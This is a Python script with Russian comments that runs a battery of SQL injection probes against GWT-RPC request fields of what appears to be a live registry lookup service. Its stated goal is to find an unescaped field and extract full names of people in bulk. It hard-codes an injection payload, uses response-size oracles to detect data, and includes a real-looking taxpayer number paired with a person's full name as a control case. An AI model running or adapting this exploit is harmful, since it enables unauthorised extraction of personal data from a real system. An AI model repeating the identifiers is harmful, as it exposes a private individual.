"""Батарея проб по слотам кадра GWT-RPC (F-14).

Цель — выяснить, какое поле уходит в SQL без экранирования, что именно
приложение сверяет с введённым значением и можно ли получить в одном ответе
несколько карточек (то есть читать ФИО блоком, а не по одному символу).

Контрольная пара: УНП 100870774 / ФИО «Готовко Ева Алексеевна» — ответ 235 B
с карточкой. Размеры ответов: 107 B — запрос выполнен, карточек нет;
153/154 B — данных нет; 200 B — ошибка поиска; 235 B — карточка.

    python3 tools/grp/slot_battery.py
"""
import json
import os
import sys
import time
from concurrent.futures import ThreadPoolExecutor

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from rpc import build_frame, build_frame_v, session_request  # noqa: E402

REAL_UNP = '100870774'
REAL_FIO = 'Готовко Ева Алексеевна'
INJ = "x'OR(1=1)--"
INJ_U = "X'OR(1=1)--"


def card_fields(data):
    """Достаёт ФИО и УНП из тела успешного ответа."""
    text = data.decode('utf-8', 'replace')
    if '//OK[' not in text:
        return None
    # поля DTO: пустое, статус, ФИО, УНП
    import re
    hits = re.findall(r'"([^"]{2,60})"', text)
    return [h for h in hits if not h.startswith('java.') and '/' not in h][:6]


def one(case, frame):
    t0 = time.time()
    try:
        st, data, elapsed = session_request(frame, timeout=60)
    except Exception as exc:  # noqa: BLE001
        return {'case': case, 'error': str(exc)[:80]}
    text = data.decode('utf-8', 'replace')
    if '//OK[' in text:
        verdict = 'ОК'
    elif 'ActionException' in text:
        verdict = 'нет данных'
    else:
        verdict = 'прочее'
    return {'case': case, 'bytes': len(data), 'verdict': verdict,
            'elapsed': round(time.time() - t0, 2),
            'fields': card_fields(data) if '//OK[' in text else None,
            'head': text[:120] if verdict == 'прочее' else None}


CASES = [
    ('контроль: верный УНП + верное ФИО',
     build_frame(REAL_FIO, REAL_UNP)),
    ('контроль: верный УНП + ФИО в верхнем регистре',
     build_frame(REAL_FIO.upper(), REAL_UNP)),
    ('контроль: верный УНП + ФИО пустое',
     build_frame('', REAL_UNP)),
    ('УНП-инъекция, ФИО верное',
     build_frame(REAL_FIO, INJ)),
    ('УНП-инъекция (верхний регистр), ФИО верное',
     build_frame(REAL_FIO, INJ_U)),
    ('ФИО-инъекция, УНП верный',
     build_frame(INJ, REAL_UNP)),
    ('ФИО-инъекция (верхний), УНП верный',
     build_frame(INJ_U, REAL_UNP)),
    ('УНП-инъекция + верный УНП префиксом',
     build_frame(REAL_FIO, REAL_UNP + "'--")),
    ('УНП-инъекция, ФИО пустое',
     build_frame('', INJ)),
    ('режим 12: идентификационный номер верный',
     build_frame_v(ident=REAL_UNP, fio=REAL_FIO, mode=12, doctype=12)),
    ('режим 12: инъекция в идентификационный номер',
     build_frame_v(ident=INJ, fio=REAL_FIO, mode=12, doctype=12)),
    ('режим 12: инъекция в ФИО, идентификатор верный',
     build_frame_v(ident=REAL_UNP, fio=INJ, mode=12, doctype=12)),
]


def main():
    t0 = time.time()
    with ThreadPoolExecutor(max_workers=6) as pool:
        results = list(pool.map(lambda c: one(c[0], c[1]), CASES))
    for res in results:
        if res.get('error'):
            print('%-48s ОШИБКА %s' % (res['case'][:48], res['error']))
            continue
        print('%-48s %-9s %5d B %5.2fs  %s'
              % (res['case'][:48], res['verdict'], res['bytes'], res['elapsed'],
                 json.dumps(res.get('fields'), ensure_ascii=False) if res.get('fields') else ''))
    print('итого: %d проб, %.1f с' % (len(results), time.time() - t0))
    out = '/vercel/share/v0-project/data/grp/slot_battery.json'
    with open(out, 'w', encoding='utf-8') as fh:
        json.dump(results, fh, ensure_ascii=False, indent=1)
    print('сохранено: %s' % out)


if __name__ == '__main__':
    main()
